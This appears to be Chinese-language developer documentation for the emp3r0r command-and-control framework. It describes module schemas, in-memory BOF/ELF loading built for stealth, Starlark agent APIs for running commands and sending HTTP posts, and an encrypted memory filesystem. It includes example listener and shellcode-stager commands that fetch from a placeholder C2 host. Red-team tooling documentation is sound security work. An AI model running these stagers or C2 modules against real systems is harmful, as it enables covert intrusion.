# 模块 JSON 模式 (参考)

单个 JSON 定义驱动模块执行。常用字段：

```jsonc
{
  "name": "string", // 唯一的模块名称 (用于 UI)
  "description": "string", // 短帮助文本
  "platform": "linux|windows|all", // 目标平台
  "arch": "amd64|386|arm64|...", // 目标架构
  "type": "script|binary|coff|starlark", // 执行类型
  "entry": "路径或命令", // 入口点 (脚本路径、可执行文件名称等)
  "args": [
    // 可选的通用参数
    { "name": "arg1", "type": "string|int|bool|binary", "default": "" },
  ],

  "script": {
    // 用于脚本模块
    "lang": "bash|powershell|python",
    "source": "inline|url|file",
    "body": "...",
  },

  "binary": {
    // 用于原生二进制文件
    "source": "URL 或本地路径",
    "filename": "可选的覆盖名称",
    "workdir": "可选的工作目录",
  },

  "coff": {
    // 用于 COFF/BOF 模块 (由 praetorian-inc/goffloader 驱动)
    "source": "URL 或本地路径到 .o 文件",
    "export": "导出函数名称", // 例如 "main" 或 "go"
    "args": [{ "name": "pid", "WireType": "INT", "Value": 123 }],
  },
}
```

注意：

- `type` 选择使用的部分 (`script`, `binary`, 或 `coff`)。
- `coff.args` 映射到 `ResolvedCoffArg` 并支持 `WireType`: `LPSTR`, `LPWSTR`, `INT`, `DWORD`, `QWORD`, `SIZE_T`, `HANDLE`, `PORT`, `UINT`, `BOOL`, `BINARY`。
- `source` 可以是 HTTPS 或捆绑路径。

## 运行方式

模块会作为控制台中的根命令暴露，命令名就是模块的字面 `name` 值。直接带标志运行即可：

```bash
<module_name> --flag value --other-flag value
```

示例：

```bash
listener --action start --stager /tmp/agent --loader /tmp/loader.bin --port 8080 --key my_secret_key --type http
shellcode_stager --DOWNLOAD_HOST <c2-ip> --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
```

模块名和模块标志会通过 Cobra/Carapace 进行补全。带固定可选值的标志也应补全其允许值。

## 开发 Go 模块

emp3r0r 中的 Go 模块通常有两种形态。

### 形态 A：内置 Go 模块（在 agent 侧由 Go 命令处理）

这是 `listener`、`file_server` 等内置模块使用的模式。

1. 在 `core/internal/def/modules.go` 中定义模块元数据和选项。
2. 在 `core/internal/cc/modules/go_module_registry.go` 里把模块映射到对应 C2 命令。
3. 在 `core/internal/agent/handler/c2cmd.go` 或 `core/internal/agent/handler/c2cmd_linux.go` 中实现 agent 侧 Cobra 命令处理逻辑。

代码库示例：

- 模块元数据（`Type: "go"`, `Exec: "built-in"`）：`core/internal/def/modules.go`
- 自动运行器映射（`builtInGoModules`）：`core/internal/cc/modules/go_module_registry.go`
- agent 执行处理函数（`runListener`、`runFileServer` 等）：`core/internal/agent/handler/c2cmd_runners.go`

当你希望模块成为一等内置能力、而不是 `core/modules/` 下的自定义目录模块时，建议使用该模式。

### 形态 B：自定义模块中构建 Go 产物

自定义模块通过 `core/modules/<module_name>/config.json` 加载，`build` 字段可在 C2 侧执行任意构建命令（包括 Go 构建）。

典型流程：

1. 创建 `core/modules/<module_name>/config.json`。
2. 在 `build` 中写 Go 构建命令，例如 `go build -o module.bin ./cmd/module`。
3. 将生成文件名写入 `agent_config.files`。
4. 选择运行类型：

- Linux 内存执行程序通常使用 `agent_config.type: "elf"`。
- `agent_config.type: "coff"` 仅用于 BOF/COFF 对象模块。

5. 在 `parameters` 与 `invocation.argv` 中定义参数传递。

相关加载/运行代码：

- 自定义模块加载器：`core/internal/cc/modules/modcustom.go`
- agent 侧运行分发（`python`、`bash`、`elf`、`coff` 等）：`core/internal/agent/modules/mod.go`
- JSON 解析/校验示例（含 Go 类型样例）：`core/internal/cc/modules/modcustom_test.go`

最小 COFF 示例：

```json
{
  "name": "whoami_bof",
  "platform": "windows",
  "arch": "amd64",
  "type": "coff",
  "coff": {
    "source": "https://example.com/whoami.x64.o",
    "export": "main",
    "args": []
  }
}
```

## Linux BOF 支持

在 Linux 上，emp3r0r 通过将 ELF 对象文件 (`.o`) 直接加载到内存中来实现类似于 BOF 的模块化。这允许在不接触磁盘的情况下隐蔽地执行小型专用模块。

JSON 模式与 COFF 模块保持一致：

```json
{
  "name": "linux_bof_module",
  "platform": "linux",
  "arch": "amd64",
  "type": "coff",
  "coff": {
    "source": "local_bof.o",
    "export": "go",
    "args": []
  }
}
```

## 开发 BOF 模块

本仓库中的 BOF 模块本质上是普通模块目录 + `agent_config.type: "coff"` + 被 `agent_config.files` 引用的 `.o` 对象文件。

建议步骤：

1. 创建 `core/modules/<module_name>/`。
2. 添加源码与 `Makefile`，输出 `.o` 文件。
3. 配置 `config.json`：
   - `agent_config.type: "coff"`
   - `agent_config.files: ["<你的对象文件>.o"]`
   - `invocation.coff.export` 指向导出符号（通常是 `go`）
   - `invocation.coff.args` 将模块参数映射为 BOF wire type
4. 可选：设置 `build: "make"`，在控制台执行模块前自动构建。

代码库示例：

- Linux Hello BOF 模块：
  - `core/modules/hello_linux/config.json`
  - `core/modules/hello_linux/hello_linux.c`
  - `core/modules/hello_linux/Makefile`
- Linux 进程句柄 BOF 模块：
  - `core/modules/process_list_handles_linux/config.json`
  - `core/modules/process_list_handles_linux/process_list_handles_linux.c`
  - `core/modules/process_list_handles_linux/Makefile`
- Windows BOF 模块配置/产物：
  - `core/modules/process_list_handles/config.json`
  - `core/modules/process_list_handles/ProcessListHandles.x64.o`

运行时实现：

- Linux COFF 执行路径：`core/internal/agent/modules/coff_linux.go`
- Windows COFF 执行路径：`core/internal/agent/modules/coff_windows.go`

## Starlark 模块 (内置脚本引擎)

emp3r0r 拥有内置的 Starlark 脚本引擎 (Go 语言实现的一种 Python 方言)。这允许你编写类似 Python 的脚本模块，它们完全在 agent 的内存中运行，无需在目标机器上安装 Python (或任何其他解释器)。

### 配置 (`config.json`)

要定义 Starlark 模块，需将 `agent_config.type` 设置为 `"starlark"`。

```json
{
  "name": "starlark_example",
  "comment": "示例 Starlark 模块",
  "platform": "generic",
  "agent_config": {
    "exec": "run.star",
    "files": ["run.star"],
    "in_memory": true,
    "type": "starlark",
    "interactive": false
  },
  "parameters": [
    {
      "name": "arg_name",
      "description": "示例参数",
      "default": "value",
      "type": "string",
      "required": false
    }
  ],
  "invocation": {
    "argv": [
      {
        "param": "arg_name"
      }
    ]
  }
}
```

### Starlark 脚本入口点

您的脚本 (如 `run.star`) 必须定义一个 `main(*args)` 函数。在脚本内部，您可以使用全局 `argv` 列表（包含配置中定义的参数），并调用 Go agent 暴露的若干内置 API：

#### 内置 API
- `read_file(path)`：读取文件并将其内容作为字符串返回。
- `write_file(path, content)`：向文件写入字符串内容。
- `list_dir(path)`：列出目录内容，返回字符串列表。
- `exists(path)`：如果路径存在返回 `True`，否则返回 `False`。
- `mkdir(path)`：递归创建目录。
- `remove(path)`：递归删除文件或目录。
- `http_get(url)`：执行 HTTP GET 请求并返回响应正文字符串。
- `http_post(url, content_type, body)`：执行 HTTP POST 请求并返回响应正文字符串。
- `exec_cmd(cmd, args=[...])`：执行系统命令并返回标准输出和错误输出。
- `list_processes()`：(仅限 Linux) 列出正在运行的进程，返回包含 `pid`、`ppid`、`name` 和 `cmdline` 的字典列表。

#### 示例脚本 (`run.star`)
```python
def main(*args):
    print("Executing Starlark module...")
    print("Arguments: " + str(argv))
    
    # 检查文件是否存在
    if exists("test.txt"):
        content = read_file("test.txt")
        print("Content: " + content)
    else:
        write_file("test.txt", "Hello from Starlark!")
        
    return "Success"
```

## 内存辅助功能

### 系统信息 (`sysinfo`)

`sysinfo` 命令 (或者 agent 端的 `!sysinfo`) 提供目标系统的全面概览，包括操作系统详情、硬件信息和网络配置，所有这些都以极小的开销收集。

### 内存支持的文件系统 (`mem://`)

emp3r0r 为 agent 操作实现了一个透明的、由内存支持的文件系统。

- **前缀**：使用 `mem://` 前缀来指定内存存储 (例如 `put --src local_file --dst mem:///remote_name`)。
- **加密**：文件在内存中透明加密。
- **自动溢出**：如果内存消耗超过限制，文件会自动溢出到加密的磁盘存储中。
